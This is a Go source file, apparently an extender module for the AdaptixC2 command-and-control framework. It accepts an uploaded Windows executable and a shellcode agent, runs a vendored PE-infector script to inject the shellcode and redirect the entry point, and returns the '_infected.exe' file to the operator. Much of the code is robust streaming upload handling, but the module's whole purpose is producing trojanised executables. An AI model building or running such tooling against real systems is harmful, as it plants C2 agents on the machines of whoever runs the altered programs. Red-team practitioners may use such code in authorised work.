package main

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"time"
)

// ─── Constants ────────────────────────────────────────────────────────────────

const (
	// Prefix of the machine-readable summary line printed by runtime/infect_cli.py.
	axeResultPrefix = "AX_RESULT "

	// Directory (inside the deployed extender) holding the committed,
	// vendored pe_infector package + pefile module (see runtime/VENDORED.md).
	vendoredRuntimeDir = "runtime"
)

var safeNameRe = regexp.MustCompile(`^[A-Za-z0-9._ -]+$`)

// ─── File Upload Handling ─────────────────────────────────────────────────────

const (
	// maxUploadBytes is the decoded size ceiling for an uploaded file.
	// Streaming removes the memory cost but not the disk cost: without this,
	// one client can write until the volume is full and take every other
	// upload down with it.
	maxUploadBytes = 256 << 20 // 200 MiB plus headroom
 
	// maxFieldBytes bounds the two values that ARE buffered in memory: object
	// keys and the "<key>_name" value. readString accumulates these, so an
	// unbounded key is a direct OOM — this is the load-bearing limit.
	maxFieldBytes = 64 << 10
 
	// Buffer sizes, not safety limits. Larger means fewer syscalls and more
	// memory per in-flight upload; together these cost ~1.3 MB per upload.
	readBufBytes  = 256 << 10
	writeBufBytes = 1 << 20
)
 
var errEscape = errors.New("unexpected escape sequence in base64 value")
 
// valueReader yields the raw bytes of a JSON string value, stopping at the
// closing quote. It must be positioned just after the opening quote. In strict
// mode it rejects escape sequences, which cannot appear in base64.
type valueReader struct {
	r       *bufio.Reader
	strict  bool
	escaped bool
	done    bool
	err     error
}
 
func (v *valueReader) Read(p []byte) (int, error) {
	switch {
	case v.err != nil:
		return 0, v.err
	case v.done:
		return 0, io.EOF
	case len(p) == 0:
		return 0, nil
	}
 
	want := len(p)
	if sz := v.r.Size(); want > sz {
		want = sz // Peek cannot exceed the buffer size
	}
	buf, perr := v.r.Peek(want)
	if len(buf) == 0 {
		v.err = perr
		if v.err == nil || v.err == io.EOF {
			v.err = io.ErrUnexpectedEOF // closing quote never arrived
		}
		return 0, v.err
	}
 
	var idx int
	if v.strict {
		// Fast path: base64 contains neither quotes nor backslashes, so a
		// plain byte scan suffices and no escape state is needed.
		idx = bytes.IndexByte(buf, '"')
		region := buf
		if idx >= 0 {
			region = buf[:idx]
		}
		if bytes.IndexByte(region, '\\') >= 0 {
			v.err = errEscape
			return 0, v.err
		}
	} else {
		idx, v.escaped = indexUnescapedQuote(buf, v.escaped)
	}
 
	if idx >= 0 {
		n := copy(p, buf[:idx])
		v.r.Discard(idx + 1) // contents plus the closing quote
		v.done = true
		if n == 0 {
			return 0, io.EOF
		}
		return n, nil
	}
	n := copy(p, buf)
	v.r.Discard(n)
	return n, nil
}
 
func indexUnescapedQuote(b []byte, escaped bool) (int, bool) {
	for i := 0; i < len(b); i++ {
		if escaped {
			escaped = false
			continue
		}
		switch b[i] {
		case '\\':
			escaped = true
		case '"':
			return i, false
		}
	}
	return -1, escaped
}
 
// payloadScanner walks a flat JSON object of string values without
// materializing any of them.
type payloadScanner struct{ r *bufio.Reader }
 
func (s *payloadScanner) skipSpace() error {
	for {
		c, err := s.r.ReadByte()
		if err != nil {
			return err
		}
		if c == ' ' || c == '\t' || c == '\r' || c == '\n' {
			continue
		}
		return s.r.UnreadByte()
	}
}
 
func (s *payloadScanner) expect(want byte) error {
	if err := s.skipSpace(); err != nil {
		return err
	}
	c, err := s.r.ReadByte()
	if err != nil {
		return err
	}
	if c != want {
		return fmt.Errorf("expected %q, found %q", want, c)
	}
	return nil
}
 
func (s *payloadScanner) peekNonSpace() (byte, error) {
	if err := s.skipSpace(); err != nil {
		return 0, err
	}
	b, err := s.r.Peek(1)
	if err != nil {
		return 0, err
	}
	return b[0], nil
}
 
// readString reads a bounded JSON string token and unescapes it properly by
// handing the raw token to encoding/json.
func (s *payloadScanner) readString() (string, error) {
	if err := s.expect('"'); err != nil {
		return "", err
	}
	raw := []byte{'"'}
	for {
		chunk, err := s.r.ReadSlice('"')
		if err != nil && err != bufio.ErrBufferFull {
			return "", err
		}
		raw = append(raw, chunk...)
		if len(raw) > maxFieldBytes {
			return "", errors.New("field exceeds length limit")
		}
		if err == nil && !endsEscaped(raw[:len(raw)-1]) {
			break
		}
	}
	var out string
	if err := json.Unmarshal(raw, &out); err != nil {
		return "", err
	}
	return out, nil
}
 
func endsEscaped(b []byte) bool {
	n := 0
	for i := len(b) - 1; i >= 0 && b[i] == '\\'; i-- {
		n++
	}
	return n%2 == 1
}
 
// saveUploadedFile streams one base64 field out of a JSON payload and onto
// disk. Peak heap is the buffer sizes above, independent of file size.
//
// The payload must be an io.Reader — passing a string here reintroduces the
// full-size allocation this function exists to avoid.
//
// Note: dir is unused, as it was in the original. outPath determines the
// destination; decide whether dir was meant to be joined with it.
func saveUploadedFile(op, dir string, payload io.Reader, key, fallbackName, outPath string) (string, error) {
	s := &payloadScanner{r: bufio.NewReaderSize(payload, readBufBytes)}
 
	// Write to a temp file alongside the destination, then rename, so a crash
	// mid-write cannot leave a truncated file at outPath. Same directory
	// matters: rename is only atomic within one filesystem.
	tmp, err := os.CreateTemp(filepath.Dir(outPath), ".upload-*")
	if err != nil {
		return "", fatal(op, "creating temp file failed: %v", err)
	}
	tmpName := tmp.Name()
	defer func() {
		tmp.Close()
		os.Remove(tmpName) // no-op once the rename has succeeded
	}()
	out := bufio.NewWriterSize(tmp, writeBufBytes)
 
	var (
		written int64
		found   bool
		name    string
	)
	nameKey := key + "_name"
 
	if err := s.expect('{'); err != nil {
		return "", fatal(op, "invalid file payload for %s: %v", key, err)
	}
	for {
		c, err := s.peekNonSpace()
		if err != nil {
			return "", fatal(op, "invalid file payload for %s: %v", key, err)
		}
		if c == '}' {
			s.r.ReadByte()
			break
		}
		if c == ',' {
			s.r.ReadByte()
			continue
		}
 
		k, err := s.readString()
		if err != nil {
			return "", fatal(op, "invalid file payload for %s: %v", key, err)
		}
		if err := s.expect(':'); err != nil {
			return "", fatal(op, "invalid file payload for %s: %v", key, err)
		}
 
		switch k {
		case key:
			if found {
				return "", fatal(op, "duplicate field %s in payload", key)
			}
			if err := s.expect('"'); err != nil {
				return "", fatal(op, "field %s is not a string", key)
			}
			dec := base64.NewDecoder(base64.StdEncoding,
				&valueReader{r: s.r, strict: true})
			// +1 so that hitting the limit is distinguishable from landing
			// exactly on it.
			written, err = io.Copy(out, io.LimitReader(dec, maxUploadBytes+1))
			if err != nil {
				return "", fatal(op, "corrupted base64 for %s: %v", key, err)
			}
			if written > maxUploadBytes {
				return "", fatal(op, "file for %s exceeds %d bytes", key, maxUploadBytes)
			}
			found = true
 
		case nameKey:
			if name, err = s.readString(); err != nil {
				return "", fatal(op, "invalid name field for %s: %v", key, err)
			}
 
		default:
			// Discard without buffering: another large file field may be here.
			if err := s.expect('"'); err != nil {
				return "", fatal(op, "field %s is not a string", k)
			}
			if _, err := io.Copy(io.Discard, &valueReader{r: s.r}); err != nil {
				return "", fatal(op, "invalid payload field %s: %v", k, err)
			}
		}
	}
 
	if !found {
		return "", fatal(op, "no file selected for %s", key)
	}
	if written == 0 {
		return "", fatal(op, "selected file for %s is empty", key)
	}
 
	if err := out.Flush(); err != nil {
		return "", fatal(op, "writing %s failed: %v", outPath, err)
	}
	if err := tmp.Sync(); err != nil {
		return "", fatal(op, "syncing %s failed: %v", outPath, err)
	}
	if err := tmp.Chmod(0o600); err != nil {
		return "", fatal(op, "setting mode on %s failed: %v", outPath, err)
	}
	if err := tmp.Close(); err != nil {
		return "", fatal(op, "closing %s failed: %v", outPath, err)
	}
	if err := os.Rename(tmpName, outPath); err != nil {
		return "", fatal(op, "moving file into %s failed: %v", outPath, err)
	}
 
	if name == "" {
		name = fallbackName
	}
	logInfo(op, "Received %s: %s (%d bytes)", key, sanitizeDisplayName(name), written)
	return name, nil
}

func sanitizeDisplayName(name string) string {
	name = filepath.Base(name)
	if !safeNameRe.MatchString(name) {
		return "uploaded file"
	}
	return name
}

func fileExists(path string) bool {
	st, err := os.Stat(path)
	return err == nil && !st.IsDir()
}

// ─── Logging Helpers ──────────────────────────────────────────────────────────

func logInfo(op, format string, a ...interface{}) {
	msg := fmt.Sprintf(format, a...)
	if op != "" {
		sendLog(op, "infect_log", msg)
	}
	fmt.Printf("[%s] %s\n", ServiceName, msg)
}

func fatal(op, format string, a ...interface{}) error {
	msg := fmt.Sprintf(format, a...)
	if op != "" {
		sendError(op, "infect_log", msg)
	}
	fmt.Printf("[%s] fatal: %s\n", ServiceName, msg)
	return fmt.Errorf("%s", msg)
}

// ─── Infect Handler ───────────────────────────────────────────────────────────

type infectSummary struct {
	Success         bool   `json:"success"`
	Output          string `json:"output"`
	Error           string `json:"error"`
	Method          string `json:"method"`
	EntryPointOld   string `json:"entry_point_old"`
	EntryPointNew   string `json:"entry_point_new"`
	Size            int64  `json:"size"`
	ShellcodeLength int64  `json:"shellcode_length"`
}

func handleInfect(operator string, args string) {
	op := "infect"

	var p InfectParams
	if err := json.Unmarshal([]byte(args), &p); err != nil {
		sendError(operator, "infect_log", fmt.Sprintf("invalid args: %v", err))
		return
	}

	method := strings.ToLower(strings.TrimSpace(p.Method))
	if method == "" {
		method = "auto"
	}
	switch method {
	case "auto", "section", "overwrite":
	default:
		sendError(operator, "infect_log", fmt.Sprintf("unknown injection method: %s", p.Method))
		return
	}

	cli := filepath.Join(ModuleDir, vendoredRuntimeDir, "infect_cli.py")
	if !fileExists(cli) {
		sendError(operator, "infect_result",
			fmt.Sprintf("runtime/infect_cli.py missing from %s — deploy with: setup.sh --ax <AdaptixC2> peinfect", ModuleDir))
		return
	}

	workDir := filepath.Join(ModuleDir, "work", fmt.Sprintf("%d", time.Now().UnixNano()))
	if err := os.MkdirAll(workDir, 0755); err != nil {
		sendError(operator, "infect_result", fmt.Sprintf("creating work dir failed: %v", err))
		return
	}
	defer os.RemoveAll(workDir)

	logInfo(op, "Work directory: %s", workDir)

	targetPath := filepath.Join(workDir, "target.bin")
	scPath := filepath.Join(workDir, "shellcode.bin")
	outPath := filepath.Join(workDir, "infected.bin")

	targetName, err := saveUploadedFile(op, workDir, strings.NewReader(p.Target), "target_content", "target.exe", targetPath)
	if err != nil {
		sendError(operator, "infect_result", err.Error())
		return
	}
	scName, err := saveUploadedFile(op, workDir, strings.NewReader(p.Shellcode), "shellcode_content", "agent.bin", scPath)
	if err != nil {
		sendError(operator, "infect_result", err.Error())
		return
	}

	outName := strings.TrimSpace(p.Out)
	if outName == "" {
		base := strings.TrimSuffix(targetName, filepath.Ext(targetName))
		outName = base + "_infected"
	}
	if !strings.HasSuffix(strings.ToLower(outName), ".exe") {
		outName += ".exe"
	}

	logInfo(op, "Injecting %s into %s (method=%s)", scName, targetName, method)

	summary, runErr := runInfectCli(operator, cli, targetPath, scPath, outPath, method)
	if runErr != nil {
		sendError(operator, "infect_result", runErr.Error())
		return
	}

	artifact, err := os.ReadFile(outPath)
	if err != nil {
		sendError(operator, "infect_result", fmt.Sprintf("reading infected file failed: %v", err))
		return
	}

	sendJSON(operator, Result{
		Action:   "infect_result",
		Success:  true,
		Output:   fmt.Sprintf("Infected %s (%s, entry point %s → %s)", targetName, summary.Method, summary.EntryPointOld, summary.EntryPointNew),
		Data:     base64.StdEncoding.EncodeToString(artifact),
		Filename: outName,
	})
}

func runInfectCli(operator, cli, targetPath, scPath, outPath, method string) (*infectSummary, error) {
	cmd := exec.Command("python3", "-B", cli,
		"--target", targetPath,
		"--shellcode", scPath,
		"--output", outPath,
		"--method", method,
	)

	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return nil, fatal(operator, "stdout pipe failed: %v", err)
	}
	var stderr strings.Builder
	cmd.Stderr = &stderr

	if err := cmd.Start(); err != nil {
		return nil, fatal(operator, "failed to start %s: %v", "python3", err)
	}

	var summary *infectSummary
	scanner := bufio.NewScanner(stdout)
	scanner.Buffer(make([]byte, 0, 64*1024), 4*1024*1024)
	for scanner.Scan() {
		line := strings.TrimRight(scanner.Text(), "\r")
		if strings.HasPrefix(line, axeResultPrefix) {
			var s infectSummary
			if err := json.Unmarshal([]byte(strings.TrimPrefix(line, axeResultPrefix)), &s); err == nil {
				summary = &s
			}
			continue
		}
		if line != "" {
			logInfo(operator, "%s", line)
		}
	}
	scanErr := scanner.Err()
	waitErr := cmd.Wait()

	if summary != nil && !summary.Success {
		return nil, fmt.Errorf("%s", firstNonEmpty(summary.Error, stderr.String()))
	}
	if waitErr != nil {
		detail := firstNonEmpty(stderr.String(), scanErrText(scanErr), waitErr.Error())
		return nil, fmt.Errorf("python3 exited abnormally: %s", strings.TrimSpace(detail))
	}
	if summary == nil {
		return nil, fmt.Errorf("python3 produced no result line (check the runtime directory)")
	}
	return summary, nil
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return strings.TrimSpace(v)
		}
	}
	return "unknown error"
}

func scanErrText(err error) string {
	if err == nil {
		return ""
	}
	return err.Error()
}